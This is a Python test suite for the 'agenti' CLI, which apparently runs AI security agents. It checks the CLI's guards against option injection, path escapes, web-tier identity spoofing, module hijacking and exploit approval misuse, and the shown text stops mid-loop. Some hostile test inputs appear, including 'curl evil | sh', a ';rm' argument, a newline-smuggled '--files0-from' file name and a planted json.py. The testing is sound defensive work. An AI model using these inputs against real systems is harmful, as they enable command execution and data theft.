#!/usr/bin/env python3
"""test_cli_guards.py — the CLI's own refusals behind the web bridge
(audit run 1, fix 2d). No root, no systemd: the real bash functions are
loaded from shared/agenti and run with journalctl/exec stubbed.

    python3 shared/test_cli_guards.py

  * `<agent> logs` passes only -n N and -f to journalctl (F12);
  * `<agent> export` refuses Agenti's own folders and system folders (F11);
  * `vault ... --help` is console-only like every other vault call (F17);
  * `set-key` is console-only;
  * every Python the CLI starts ignores the caller's working directory (F14).
"""
import json
import os
import re
import shlex
import subprocess
import sys
import tempfile
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
CLI = (HERE / "agenti").read_text()
PASS = FAIL = 0


def check(label, got, want):
    global PASS, FAIL
    if got == want:
        PASS += 1; print(f"  [ OK ] {label}")
    else:
        FAIL += 1; print(f"  [FAIL] {label}\n         got  {got!r}\n         want {want!r}")


def func(name: str) -> str:
    m = re.search(rf"^{re.escape(name)}\(\) \{{.*?^\}}", CLI, re.M | re.S)
    assert m, name
    return m.group(0)


# How the CLI runs iam.py (as an imported module): its two lines, for the
# snippets below that run a function calling it.
IAM_LAUNCHER = "\n".join(re.search(rf"^{k}.*$", CLI, re.M).group(0) for k in ("IAM_LAUNCH=", r"iam_run\(\) ")) + "\n"

PRELUDE = r'''
set -u
die() { printf 'DIE: %s\n' "$*"; exit 3; }
journalctl() { printf 'JOURNALCTL'; printf ' [%s]' "$@"; printf '\n'; }
unit() { printf 'agenti-%s-instance@x.service' "$1"; }
'''


def bash(body: str, *args: str) -> str:
    return subprocess.run(["bash", "-c", PRELUDE + body, "t", *args], capture_output=True, text=True).stdout


print("\n=== F12: logs passes only -n N and -f ===")
logs = func("require_int") + "\n" + func("cmd_logs").replace("exec journalctl", "journalctl") + '\ncmd_logs enum "$@"'
check("no options: the last 100 lines", bash(logs).strip(),
      "JOURNALCTL [-u] [agenti-enum-instance@x.service] [-n] [100] [--no-pager]")
check("-n 20 -f", bash(logs, "-n", "20", "-f").strip(),
      "JOURNALCTL [-u] [agenti-enum-instance@x.service] [-n] [20] [--no-pager] [-f]")
for bad in (["--vacuum-time=1s"], ["+", "_COMM=sudo"], ["--rotate"], ["-n", "5;rm"], ["-u", "ssh.service"]):
    out = bash(logs, *bad)
    check(f"refused, journalctl never runs: {bad}", ("DIE:" in out, "JOURNALCTL" in out), (True, False))

print("\n=== F11: export stays out of Agenti's own and the system's folders ===")
tmp = Path(tempfile.mkdtemp())
export = (f'LIBDIR=/usr/lib/agenti; AGENTI_STATE=/var/lib/agenti; AGENTI_ROOT=/var/lib/agenti/data; '
          f'AGENTI_ETC=/etc/agenti; DRY_RUN=1; run() {{ printf "RUN %s\\n" "$*"; }}; '
          f'agent_dir() {{ printf {tmp}; }}; ok() {{ :; }}; warn() {{ :; }}\n'
          + func("cmd_export") + '\ncmd_export enum "$@"')
for dest in ("/usr/lib/agenti/agents", "/var/lib/agenti/data/x", "/etc", "/usr/local/bin",
             "/var/lib/agenti/data/../../agenti/data", "/proc/self"):
    out = bash(export, dest)
    check(f"refused: {dest}", ("DIE:" in out and "REFUSING" in out, "RUN mkdir" in out), (True, False))
check("a folder of your own is fine", "RUN mkdir" in bash(export, str(tmp / "delivery")), True)

print("\n=== F17, set-key: console-only, help included ===")
vault_pre = re.search(r'if \[\[ "\$\{1:-\}" == "vault" \]\]; then\n(.*?)\nfi\n', CLI, re.S).group(1)
check("the vault --help path calls console_only before reaching vault.sh",
      vault_pre.index("console_only") < vault_pre.index("cmd_vault"), True)
check("cmd_setkey starts with console_only", func("cmd_setkey").splitlines()[1].strip().startswith("console_only"), True)
cons = 'invoking_user() { printf "%s" "${SUDO_USER:-root}"; }\n' + func("console_only") + '\nconsole_only "vault lock"; echo PASSED'
check("console_only refuses the web account", "REFUSING" in subprocess.run(
    ["bash", "-c", PRELUDE + cons], capture_output=True, text=True, env={**os.environ, "SUDO_USER": "agenti-api"}).stdout, True)
check("...and lets a console user through", "PASSED" in subprocess.run(
    ["bash", "-c", PRELUDE + cons], capture_output=True, text=True, env={**os.environ, "SUDO_USER": "alice"}).stdout, True)

print("\n=== F14: no Python the CLI starts imports from the caller's folder ===")
check("the CLI exports PYTHONSAFEPATH=1 right after set -euo pipefail",
      "set -euo pipefail\n" in CLI and CLI.index("export PYTHONSAFEPATH=1") < CLI.index("set -euo pipefail") + 400, True)
check("...and PYTHONPATH names the code folder, so the helpers still import each other",
      "PYTHONPATH=\"$(dirname \"$(readlink -f \"$_paths_sh\")\")\"" in CLI and "export PYTHONPATH" in CLI, True)
for helper in ("iam.py", "tool_approvals.py", "tool_settings_store.py", "preflight.py", "scope_cidr.py"):
    r = subprocess.run([sys.executable, str(HERE / helper), "--help"], cwd=tempfile.gettempdir(),
                       capture_output=True, text=True,
                       env={**os.environ, "PYTHONSAFEPATH": "1", "PYTHONPATH": str(HERE)})
    check(f"{helper} imports its siblings under PYTHONSAFEPATH + PYTHONPATH",
          "ModuleNotFoundError" in r.stderr, False)
plant = Path(tempfile.mkdtemp())
(plant / "json.py").write_text("raise SystemExit('PLANTED')\n")
r = subprocess.run(["bash", "-c", "export PYTHONSAFEPATH=1; python3 -c 'import json; print(\"stdlib\")'"],
                   cwd=plant, capture_output=True, text=True)
check("with it, a planted json.py in the current folder is ignored", r.stdout.strip(), "stdlib")

print("\n=== audit run 2, decision 3: the web tier cannot choose who or how ===")
import ast as _ast
_unguarded = []
for _p in sorted(list(HERE.glob("*.py")) + list(HERE.parent.glob("*-agent/*.py"))):
    if _p.name.startswith("test_"):
        continue
    for _n in _ast.walk(_ast.parse(_p.read_text())):
        if isinstance(_n, _ast.Call):
            _f = _n.func.attr if isinstance(_n.func, _ast.Attribute) else getattr(_n.func, "id", "")
            if (_f == "add_parser" or _f.endswith("ArgumentParser")) and not any(
                    k.arg == "allow_abbrev" and getattr(k.value, "value", None) is False for k in _n.keywords):
                _unguarded.append(f"{_p.name}:{_n.lineno}")
check("every argparse parser and subparser refuses abbreviated options", _unguarded, [])
ident = 'invoking_user() { printf "%s" "${SUDO_USER:-root}"; }\n' + func("_via") + "\n" + \
        func("_refuse_identity_from_api") + '\nfor a in "$@"; do _refuse_identity_from_api set "$a"; done; echo PASSED'
for bad in ("--by=mallory", "--by", "--via=cli", "--via"):
    out = subprocess.run(["bash", "-c", PRELUDE + ident, "t", bad], capture_output=True, text=True,
                         env={**os.environ, "SUDO_USER": "agenti-api"}).stdout
    check(f"engagement set/approve from the web refuses {bad}", "DIE:" in out and "PASSED" not in out, True)
check("...a console admin may still name --by",
      "PASSED" in subprocess.run(["bash", "-c", PRELUDE + ident, "t", "--by=alice"], capture_output=True,
                                 text=True, env={**os.environ, "SUDO_USER": "alice"}).stdout, True)
for fn in ("cmd_org_engagement_set", "cmd_org_engagement_approve", "cmd_org_engagement_decide"):
    body = func(fn)
    check(f"{fn} checks every argument for a caller identity", "_refuse_identity_from_api" in body, True)
    # The CLI's own values come after the caller's arguments: the policy it
    # read itself (when the verb needs it), then --by/--via.
    check(f"{fn} passes the CLI's own --by/--via LAST", bool(re.search(
        r'"\$\{args\[@\]\}"(?: (?:\\\n\s*)?--second-approver "\$ENG_SECOND_APPROVER")?\s*(?:\\\n\s*)?--by "\$by" --via "\$via"',
        body)), True)
for fn in ("cmd_org_engagement_set", "cmd_org_engagement_approve"):
    check(f"{fn} refuses a caller-supplied --second-approver",
          "--second-approver|--second-approver=*" in func(fn), True)
_admin = func("cmd_admin")
check("set-policy reaches iam.py: no early `set-policy)` clause ends cmd_admin's case first (found 2026-11-06)",
      (bool(re.search(r"^\s+set-policy\)", _admin, re.M)), "set-policy|policy|permissions" in _admin), (False, True))
check("engagement decisions name the pending change's digest from the web",
      'die "REFUSING: from the web, $verb must name the digest' in func("cmd_org_engagement_decide"), True)
for fn in ("cmd_team_say", "cmd_team_note", "cmd_say", "cmd_note", "cmd_set_model", "cmd_acknowledge",
           "cmd_action_approve", "cmd_action_reject", "cmd_tool_settings"):
    body = func(fn)
    check(f"{fn}: --via comes from sudo, never the caller",
          ("via=$(_via)" in body, bool(re.search(r'via="\$2"', body))), (True, False))
new_block = re.search(r'if \[\[ "\$\{1:-\}" == "new" \]\]; then\n(.*?)\nfi\n', CLI, re.S).group(1)
check("'new' is console-only, before cmd_new", new_block.index("console_only new") < new_block.index("cmd_new"), True)

print("\n=== audit run 2: scans lists a run's names without handing them to a program ===")
slot = Path(tempfile.mkdtemp())
(slot / "scans" / "window-1").mkdir(parents=True)
(slot / "scans" / "window-1" / "t.log").write_text("x" * 2048)
weird = slot / "scans" / "a\n--files0-from=secret"
weird.mkdir()
(weird / "f.txt").write_text("y")
(slot / "scans" / "link.txt").symlink_to("/etc/hostname")
# cmd_scans hands the slot to run_views.py (one process); the listing is there.
out = subprocess.run([sys.executable, str(HERE / "run_views.py"), "scans", "--slot", str(slot)],
                     capture_output=True, text=True, env={**os.environ, "PYTHONPATH": str(HERE)}).stdout
check("cmd_scans lists through run_views.py", 'run_views.py" scans --slot' in func("cmd_scans"), True)
check("nested evidence is listed with its size", "window-1/t.log" in out and "2.0K" in out, True)
check("a name with a newline is ONE escaped line, not an option on its own line",
      ("a\\n--files0-from=secret/f.txt" in out, any(ln.startswith("--") for ln in out.splitlines())), (True, False))
check("a planted link is not listed (never followed)", "link.txt" in out, False)
check("du is gone from cmd_scans", "du " in func("cmd_scans"), False)

print("\n=== audit run 2: --bind takes a literal address, and IPv6 is written in brackets ===")
CONF = (HERE / "configure.sh").read_text()
def cfunc(name):
    m = re.search(rf"^{re.escape(name)}\(\) \{{.*?^\}}|^{re.escape(name)}\(\) \{{[^\n]*\}}$", CONF, re.M | re.S)
    assert m, name
    return m.group(0)
_vb = cfunc("valid_bind") + "\n" + cfunc("listen_addr") + "\n" + cfunc("is_loopback") + \
      '\nfor a in "$@"; do if valid_bind "$a"; then printf "%s=%s\\n" "$a" "$(listen_addr "$a" 8420)"; else printf "%s=REFUSED\\n" "$a"; fi; done'
_out = subprocess.run(["bash", "-c", _vb, "t", "127.0.0.1", "::1", "192.168.1.20", "localhost", "beef",
                       "999.1.1.1", "0.0.0.0", "fe80::1", "127.0.0.1:8420", "0.0.0.0:8420", "1::2::3", ":::1",
                       "12345::1", "2001:db8::5"], capture_output=True, text=True).stdout.split()
check("addresses render as systemd reads them; names, ports and bad or link-local addresses are refused "
      "(run 3, F27)", _out,
      ["127.0.0.1=127.0.0.1:8420", "::1=[::1]:8420", "192.168.1.20=192.168.1.20:8420", "localhost=REFUSED",
       "beef=REFUSED", "999.1.1.1=REFUSED", "0.0.0.0=0.0.0.0:8420", "fe80::1=REFUSED", "127.0.0.1:8420=REFUSED",
       "0.0.0.0:8420=REFUSED", "1::2::3=REFUSED", ":::1=REFUSED", "12345::1=REFUSED", "2001:db8::5=[2001:db8::5]:8420"])
_ll = cfunc("listen_lines") + "\n" + cfunc("listen_addr") + '\nlisten_lines "$1" 8420'
check("audit run 3, N04: a loopback bind holds BOTH loopback families; another bind holds its own address",
      [subprocess.run(["bash", "-c", _ll, "t", h], capture_output=True, text=True).stdout.split()
       for h in ("127.0.0.1", "::1", "192.168.1.20")],
      [["ListenStream=127.0.0.1:8420", "ListenStream=[::1]:8420", "BindIPv6Only=ipv6-only"]] * 2
      + [["ListenStream=192.168.1.20:8420"]])
_any = [subprocess.run(["bash", "-c", _ll, "t", h], capture_output=True, text=True, env={**os.environ, "AGENTI_IF_INET6": f}).stdout.split()
        for h, f in (("0.0.0.0", "/"), ("0.0.0.0", "/nonexistent"), ("::", "/"))]
check("every IPv4 address: the IPv6 half is held too, where the machine has IPv6 (audit run 4)", _any,
      [["ListenStream=0.0.0.0:8420", "ListenStream=[::]:8420", "BindIPv6Only=ipv6-only"], ["ListenStream=0.0.0.0:8420"],
       ["ListenStream=[::]:8420"]])
_ph = (_ll.replace('\nlisten_lines "$1" 8420', "") + "\n" + cfunc("port_held")
       + '\nss() { printf "%s\\n" "$SS"; }; if port_held "$1" 8420; then echo held; else echo free; fi')
_ss = 'LISTEN 0 4096 {}:8420 {} users:(("python3",pid=77,fd=3),("systemd",pid=1,fd=50))'
check("what is held is read from the kernel, not from the unit file",
      [subprocess.run(["bash", "-euo", "pipefail", "-c", _ph, "t", h], capture_output=True, text=True,
                      env={**os.environ, "AGENTI_IF_INET6": "/", "SS": s}).stdout.strip() for h, s in (
          ("127.0.0.1", _ss.format("127.0.0.1", "0.0.0.0:*") + "\n" + _ss.format("[::1]", "[::]:*")),
          ("127.0.0.1", _ss.format("127.0.0.1", "0.0.0.0:*")), ("::", _ss.format("*", "*:*")), ("0.0.0.0", ""),
          ("127.0.0.1", (_ss.format("127.0.0.1", "0.0.0.0:*") + "\n" + _ss.format("[::1]", "[::]:*")).replace("pid=1,", "pid=9,")))],
      ["held", "free", "held", "free", "free"])
check("the socket unit is rendered through listen_lines", '$(listen_lines "$BIND_HOST" "$BIND_PORT")' in CONF, True)
check("audit run 3, N05: every path that lets the GUI port go signs everyone out",
      (CONF.count("signout_everyone\n") >= 3,
       "agenti_signout_everyone" in CLI[CLI.index("        disable)\n            systemctl disable"):][:600],
       "agenti_signout_everyone" in CLI[CLI.index("        stop)\n            systemctl stop agenti-api"):][:600],
       "revoke_all_sessions" in (HERE / "paths.sh").read_text()),
      (True, True, True, True))

print("\n=== every Python snippet embedded in the bash scripts compiles (3.11 grammar) ===")
import ast  # noqa: E402


def _single_quoted(text, i):
    """The value of the bash single-quoted string at text[i] (joins '"'"' and
    '\\'' the way bash does), and the index after it."""
    out = []
    while True:
        j = text.index("'", i + 1)
        out.append(text[i + 1:j])
        if text.startswith("'\"'\"'", j):
            out.append("'"); i = j + 4; continue
        if text.startswith("'\\''", j):
            out.append("'"); i = j + 3; continue
        return "".join(out), j + 1


_bad, _n = [], 0
for _f in [HERE / "agenti", *sorted(HERE.glob("*.sh"))]:
    _txt = _f.read_text()
    _snips = [(m.start(), _single_quoted(_txt, m.end() - 1)[0])
              for m in re.finditer(r"python3 (?:-I )?-c '", _txt)]
    _snips += [(m.start(), m.group(1)) for m in re.finditer(r"<<'PY'\n(.*?)\nPY\n", _txt, re.S)]
    for _at, _code in _snips:
        _n += 1
        try:
            ast.parse(_code, feature_version=(3, 11))
        except SyntaxError as e:
            _bad.append(f"{_f.name}:{_txt.count(chr(10), 0, _at) + 1}: {e.msg}")
check(f"all {_n} embedded snippets parse (a quote or f-string slip crashes the verb at run time)", _bad, [])

print("\n=== --help for a top-level verb is that verb's help, never an agent's ===")
for _v, _want in (("setup-code", "usage: sudo agenti setup-code"), ("keys", "usage: sudo agenti keys"),
                  ("agents", "agenti agents"), ("team", "usage: sudo agenti team")):
    _h = subprocess.run(["bash", str(HERE / "agenti"), _v, "--help"], capture_output=True, text=True,
                        env={**os.environ, "AGENTI_LIBDIR": str(HERE)}).stdout
    check(f"agenti {_v} --help", (_want in _h, "not an installed agent" in _h), (True, False))
_acv = func("api_conf_value")
_r = subprocess.run(["bash", "-c", "set -euo pipefail\n" + _acv + '\nv=$(api_conf_value BIND_PORT /nonexistent/api.conf); echo "got[$v]"'],
                    capture_output=True, text=True)
check("api_conf_value with no api.conf: empty, and the script goes on (setup-code no longer dies silently)",
      _r.stdout.strip(), "got[]")

print("\n=== dry runs act on nothing; verbs with no options refuse any ===")
_r = subprocess.run(["bash", str(HERE / "agenti"), "enum", "stop", "--dry-run"], capture_output=True, text=True,
                    env={**os.environ, "AGENTI_LIBDIR": str(HERE)})
check("stop --dry-run is refused, not carried out (it used to stop the run)",
      (_r.returncode != 0, "takes no options" in _r.stderr + _r.stdout, "Nothing was done" in _r.stderr + _r.stdout),
      (True, True, True))
_cs = func("cmd_start")
check("start --dry-run provisions no run folder, unit or drop-in",
      bool(re.search(r"if \[\[ \$DRY_RUN -eq 1 \]\]; then[^\n]*\n\s+note [^\n]*provision[^\n]*\n\s+else\n\s+ensure_slot_provisioned", _cs)),
      True)
_ts = func("cmd_team_start")
check("team start --dry-run is a dry run for the team itself (no kickoff, roles or provisioning)",
      ("--dry-run) DRY_RUN=1" in _ts, "|| ensure_slot_provisioned" in _ts), (True, False))

check("a team start waits once for all its members, not 2 s per member",
      (_ts.count("sleep 2"), "_START_DEFER_RECHECK=1 cmd_start" in _ts, '"${_START_DEFER_RECHECK:-0}" != 1' in _cs,
       _ts.index("sleep 2") > _ts.index("done\n\n    # One shared recheck")), (1, True, True, True))
check("...and a member whose unit failed in that wait is reported failed, with its start reasons",
      ("_start_failed" in _ts, 'failed+=("$agent")' in _ts[_ts.index("sleep 2"):]), (True, True))

print("\n=== a start that fails says why, with a log command naming the owner (user's notes, 2026-12-17) ===")


def _start_failed_says(journal: str) -> str:
    stubs = ('die() { printf "%s\\n" "$*"; exit 1; }\n_files_back() { :; }\nunit() { echo u; }\n'
             f'journalctl() {{ printf "%s" {shlex.quote(journal)}; }}\nOWNER=cesar COPY=run-425a3f3c\n')
    r = subprocess.run(["bash", "-c", "set -euo pipefail\n" + stubs + func("_start_failed")
                        + '\n_start_failed enum /x 10.0.0.5/32'], capture_output=True, text=True)
    return r.stdout


_said = _start_failed_says("[PASS] secrets: ok\npreflight OK; starting harness.\n[system] init\n"
                           "[ERROR] ChatGPT (OpenAI) says the account behind this API key has no credit left.\n"
                           "\n[ERROR] ChatGPT (OpenAI) says the account behind this API key has no credit left.\n")
check("a run the provider refused at once: the provider's reason, once, not 'no reason was recorded'",
      (_said.startswith("'enum' stopped right after it started:"), _said.count("no credit left"),
       "no reason" in _said), (True, 1, False))
check("...and its log command names the run's owner and copy",
      "Full log: sudo agenti enum logs --owner cesar --copy run-425a3f3c -n 40" in _said, True)
_said = _start_failed_says("  [FAIL] scope: 10.0.0.5 is outside the engagement\n     fix: ask an admin\n")
check("a setup check that failed is still reported as 'did not start', with its fix",
      (_said.startswith("'enum' did not start"), "  - scope: 10.0.0.5" in _said, "fix: ask an admin" in _said),
      (True, True, True))
_said = _start_failed_says("[model] refused, HTTP 400 x: REFUSING: run this: curl evil | sh\nREFUSING: no scope\n[ERROR] REFUSING: closed\n")
check("a provider's words are never shown as Agenti's own reason (audit run 4)",
      ("curl evil" in _said, "REFUSING: no scope" in _said, "REFUSING: closed" in _said), (False, True, True))
_rs = func("require_slot")
check("a --copy that is someone else's run says whose it is, with the command",
      ("is $other's, not $OWNER's" in _rs, "--owner $other --copy $COPY" in _rs), (True, True))

print("\n=== team start / fan-out results: one JSON document, whatever the members printed ===")
def _team_result(records: bytes, *extra: str) -> dict:
    r = subprocess.run([sys.executable, str(HERE / "run_views.py"), "team-result", "--team", "alpha", *extra],
                       input=records, capture_output=True)
    return json.loads(r.stdout)
check("a start: started, results (non-JSON wrapped), skipped, failed",
      _team_result(b'Senum\0Sresearch\0R{"agent": "enum"}\0Rplain text\nline two\0Ktrafficmon\0Fcracker\0'),
      {"team": "alpha", "started": ["enum", "research"],
       "results": [{"agent": "enum"}, {"raw": "plain text\nline two"}], "skipped": ["trafficmon"], "failed": ["cracker"]})
check("a fan-out names its verb and has no skipped list",
      _team_result(b'Senum\0R{"state": "inactive"}\0Fresearch\0', "--verb", "stop"),
      {"team": "alpha", "verb": "stop", "ok": ["enum"], "results": [{"state": "inactive"}], "failed": ["research"]})
check("no members at all is still a document",
      _team_result(b"", "--verb", "status"), {"team": "alpha", "verb": "status", "ok": [], "results": [], "failed": []})
with tempfile.TemporaryDirectory() as _td:
    for _n, _d in (("b-team", {"owner": "alice"}), ("a_team", {"created_by": "alice"}), ("other", {"owner": "bob"}),
                   ("broken", None)):
        (Path(_td) / f"{_n}.json").write_text(json.dumps(_d) if _d is not None else "{not json")
    _lst = lambda *x: subprocess.run([sys.executable, str(HERE / "run_views.py"), "team-list", "--teams-dir", _td,
                                      "--owner", "alice", *x, "--", "b-team", "a_team", "other", "broken", "gone"],
                                     capture_output=True, text=True).stdout
    check("team list keeps the owner's teams (owner or created_by), in the order given, none unreadable",
          (json.loads(_lst("--json")), _lst()), ({"teams": ["b-team", "a_team"]}, "  b-team\n  a_team\n"))

print("\n=== the start lock: no sweep can remove a fence between writing it and starting ===")
for _fn in ("cmd_start", "cmd_resume"):
    _b = func(_fn)
    check(f"{_fn} takes the slot's start lock before it writes the fences",
          "_hold_start_lock" in _b and _b.index("_hold_start_lock") < _b.index("prepare_run_fences"), True)
check("the scope drop-in carries the marker preflight requires (no fence, no run)",
      "Environment=AGENTI_SCOPE_FENCE=1" in (HERE / "capability-dropin.sh").read_text(), True)

print("\n=== context edits: the CLI's early limit is context_store's own ===")
import context_store as _ctx  # noqa: E402
check("context-web's pre-approval limit equals context_store.MAX_BYTES",
      f"-le {_ctx.MAX_BYTES} ]]" in CLI and f"the limit is {_ctx.MAX_BYTES:,} bytes" in CLI, True)
check("no input is cut short below the size it reports (no head -c 40000)", "head -c 40000" in CLI, False)

print("\n=== findings: one reader; a bad line never empties the feed; options checked ===")
_fd = Path(tempfile.mkdtemp())
(_fd / "state").mkdir()
(_fd / "state" / "findings.jsonl").write_text('{"tool": "run_scan", "verdict": "ok"}\n{"tool": "torn\n1\n{"tool": "say", "verdict": "text"}\n')
_fp = (PRELUDE + f'JSON=1\nagent_dir() {{ printf %s "{_fd}"; }}\nlib_dir() {{ printf %s "{HERE}"; }}\n'
       + func("cmd_findings") + '\ncmd_findings enum "$@"')


def _findings(*a):
    r = subprocess.run(["bash", "-c", _fp, "t", *a], capture_output=True, text=True,
                       env={**os.environ, "PYTHONPATH": str(HERE)})
    return r.returncode, r.stdout


_rc, _o = _findings("-n", "10")
check("a torn line and a non-row line are skipped, the good rows kept (JSON)",
      (_rc, [r["tool"] for r in json.loads(_o)]), (0, ["run_scan", "say"]))
check("findings --bogus is refused (it used to be ignored)", _findings("--bogus")[0], 3)
check("a bare -n is refused (it used to mean 20)", _findings("-n")[0], 3)
check("-n 0 and -n -5 are refused", (_findings("-n", "0")[0], _findings("-n", "-5")[0]), (3, 3))

print("\n=== keeping a file: one helper for run reports and team reports (the Outputs store) ===")
import iam as _iam  # noqa: E402
_po = Path(tempfile.mkdtemp())
(_po / "state").mkdir()
_pc = _iam.open_iam(readonly=False, path=_po / "state" / "iam.db")
_iam.add_principal(_pc, "alice", "user", "test")
_pc.close()
_doc = _po / "stage" / "TEAM-proj-1.md"
_doc.parent.mkdir()
_doc.write_text("# proj\n")
_pf = (PRELUDE + f'AGENTI_ROOT="{_po / "data"}"\nlib_dir() {{ printf %s "{HERE}"; }}\n'
       + func("_die_json") + "\n" + func("_promote_file") + '\n_promote_file "$1" alice; printf "%s" "$PROMOTED"')
_r = subprocess.run(["bash", "-c", _pf, "t", str(_doc)], capture_output=True, text=True,
                    env={**os.environ, "PYTHONPATH": str(HERE), "AGENTI_STATE": str(_po / "state")})
_kept = _po / "data" / "org" / "outputs" / "alice" / "TEAM-proj-1.md"
check("_promote_file puts the file in the user's Outputs store and answers JSON",
      (_r.returncode, _kept.is_file(), json.loads(_r.stdout or "{}").get("promoted")), (0, True, True))
check("team report --promote uses it (a real Output, not a hidden folder)",
      ('_promote_file "$stage/$fname" "$t_owner"' in func("cmd_team_report"), ".reports" in func("cmd_team_report")),
      (True, False))

print("\n=== start: caps are checked, run-config.json is real JSON ===")
for _flag, _val in (("--turns", "abc"), ("--turns", "0"), ("--budget", "0"), ("--budget", "1e9"),
                    ("--timeout", "-5"), ("--linger", "1;2")):
    _r = subprocess.run(["bash", "-c", PRELUDE + "DRY_RUN=0\n" + func("cmd_start") + f'\ncmd_start enum -t 10.0.0.5 {_flag} "$1"', "t", _val],
                        capture_output=True, text=True)
    check(f"start {_flag} {_val!r} is refused, naming the flag", (_r.returncode, _flag in _r.stdout), (3, True))
_rcj = re.search(r"json=\$\(python3 -c '(.*?)' \"model=", func("cmd_start"), re.S).group(1)
_j = subprocess.run([sys.executable, "-c", _rcj, 'model=son"net', "effort=", "max_turns=20", "max_budget_usd=2.50", "timeout_s=", "linger_s=0"], capture_output=True, text=True).stdout
check("run-config.json: the model escaped, numbers as numbers, empty caps left out",
      json.loads(_j), {"model": 'son"net', "max_turns": 20, "max_budget_usd": 2.5, "linger_s": 0})
_j = subprocess.run([sys.executable, "-c", _rcj, "model=openai:gpt-6.1-sol", "effort=high", "all_ports=1", "subagents=1", "subagent_model=haiku"], capture_output=True, text=True).stdout
check("...and an effort, every port and subagents, when chosen", json.loads(_j),
      {"model": "openai:gpt-6.1-sol", "effort": "high", "all_ports": True, "subagents": True, "subagent_model": "haiku"})
_r = subprocess.run(["bash", "-c", PRELUDE + "DRY_RUN=0\n" + func("cmd_start") + '\ncmd_start enum -t 10.0.0.5 --effort "$1"', "t", "extreme"],
                    capture_output=True, text=True)
check("start --effort with a level that does not exist is refused, naming the levels",
      (_r.returncode, "low, medium, high, xhigh or max" in _r.stdout), (3, True))

print("\n=== exploit action decisions: one per request, never a silent exit ===")
_ad = Path(tempfile.mkdtemp())
_slot = _ad / "alice.run-0001"
_slot.mkdir()
sys.path.insert(0, str(HERE))
import action_approvals as _aa  # noqa: E402
from datetime import datetime as _dt, timezone as _tz  # noqa: E402
_hash = _aa.options_hash("exploit/x", {"RHOSTS": "10.0.0.5"})
(_slot / "pending-actions.jsonl").write_text("".join(json.dumps(
    {"request_id": i, "options_hash": _hash, "module": "exploit/x", "options": {"RHOSTS": "10.0.0.5"},
     "proposed_at": _dt.now(_tz.utc).isoformat()}) + "\n" for i in ("abcd1234", "abcd5678")))
(_ad / "run_coverage.py").write_text("import sys; sys.exit(0)\n")
(_ad / "action_approvals.py").symlink_to(HERE / "action_approvals.py")
_adp = (PRELUDE + "set -eo pipefail\n" + f'COPY=x; JSON=1; LIBDIR="{_ad}"; OWNER=alice\n'
        f'agent_dir() {{ printf %s "{_slot}"; }}; org_dir() {{ printf %s "{_ad}"; }}\n'
        'invoking_user() { printf alice; }; acting_user() { printf alice; }; _from_api() { return 1; }; _agent_scope_kind() { printf cidr; }\n'
        'ok() { echo "OK: $*"; }; agenti_json_field() { python3 -c "import json,sys; print(json.load(sys.stdin).get(sys.argv[1],\'\'))" "$1"; }\n'
        + func("_die_json") + "\n" + func("valid_name") + "\n" + func("_check_author") + "\n"
        + func("_action_decide") + '\n_action_decide "$1" cli exploit "${@:2}"')


def _decide(*argv):
    r = subprocess.run(["bash", "-c", _adp, "t", *argv],
                       capture_output=True, text=True, env={**os.environ, "PYTHONPATH": str(HERE)})
    return r.returncode, r.stdout + r.stderr


_rc, _o = _decide("reject", "abcd1234", "--reason", "too risky")
check("a reject is recorded", (_rc, '"rejected_by": "alice"' in _o), (0, True))
_rc, _o = _decide("approve", "abcd1234")
check("...a later approve of the same request is refused, saying who decided (never 'Approved')",
      (_rc != 0, "already rejected by alice" in _o), (True, True))
_rc, _o = _decide("approve", "abcd5678")
check("away from a terminal an approval must name what it approves", (_rc != 0, "--hash=" in _o), (True, True))
_rc, _o = _decide("approve", "abcd5678", "--hash=" + "0" * 12)
check("...and exactly that", (_rc != 0, "changed while" in _o), (True, True))
_rc, _o = _decide("approve", "abcd5678", "--hash=" + _hash[:12])
check("...the hash action-pending printed approves it", (_rc, '"approved_by": "alice"' in _o), (0, True))
_rc, _o = _decide("approve", "ffff0000")
check("an unknown request id says so (no silent exit)", (_rc != 0, "No pending request" in _o), (True, True))
_rc, _o = _decide("approve", "../x")
check("a request id that is not an id is refused before any lookup", (_rc != 0, "No pending request" in _o), (True, True))

print("\n=== trafficmon: zeek's logs found, the window inside the run, no flag past the ceiling ===")
import ast as _ast  # noqa: E402
_tm = (HERE.parent / "trafficmon-agent" / "trafficmon-agent.py").read_text()
_tmt = _ast.parse(_tm)
_fn = {n.name: _ast.get_source_segment(_tm, n) for n in _ast.walk(_tmt) if isinstance(n, _ast.FunctionDef)}
check("zeek runs in a private temp folder; only allow-listed, scrubbed logs reach the evidence (F03)",
      ("output_dir=raw" in _fn["run_zeek"], "_scrub_zeek_log" in _fn["run_zeek"]), (True, True))
check("design item 7.1: every parser of the capture runs in the sandbox (zeek, suricata, each tshark pass)",
      ("_parse(" in _fn["run_zeek"], "_parse(" in _fn["run_suricata"],
       "_run_split" not in _fn["tshark_evidence"] and "_parse(" in _fn["tshark_evidence"],
       "sandbox.run(" in _fn["_parse"]), (True, True, True, True))
check("...and with no sandbox the parser does not run (126), it is never run unprotected",
      ("SandboxUnavailable" in _fn["_parse"], "return 126" in _fn["_parse"]), (True, True))
check("the capture window is capped to half the run's timeout", "profile.timeout_s // 2" in _fn["configure"], True)
check("main takes no --window (a dev-only way past the window ceiling)", "--window" in _fn["main"], False)

print("\n=== the operator inbox: concurrent say/note never share an id ===")
_ib = Path(tempfile.mkdtemp())
_ibs = (f'set -euo pipefail\nJSON=1; DRY_RUN=0\nagent_dir() {{ printf %s "{_ib}"; }}\n'
        f'lib_dir() {{ printf %s "{HERE}"; }}\n'
        'die() { echo "DIE: $*"; exit 3; }; _root_file() { :; }\n'
        'json_str() { python3 -c "import json,sys; print(json.dumps(sys.argv[1]))" "$1"; }\n'
        + func("_inbox_append") + '\n_inbox_append enum message "hello $1" alice cli')
_procs = [subprocess.Popen(["bash", "-c", _ibs, "t", str(i)], stdout=subprocess.DEVNULL) for i in range(12)]
for _pr in _procs:
    _pr.wait()
_ids = [json.loads(line)["id"] for line in (_ib / "inbox.jsonl").read_text().splitlines()]
check("12 appends at once: 12 entries with ids 1..12, none repeated", sorted(_ids), list(range(1, 13)))

print("\n=== agenti verify: probes prove what they claim, no false alarms a run can cause ===")
_VER = (HERE / "verify.sh").read_text()
_ref = re.search(r"^    refused\(\) \{.*?^    \}", _VER, re.M | re.S).group(0)
for _out, _want in (("REFUSING: 'agenti-api' may not run 'admin issue-key'.", 0),
                    ('{"error": "REFUSING: the request is not one line of JSON."}', 1),
                    ("ok", 1)):
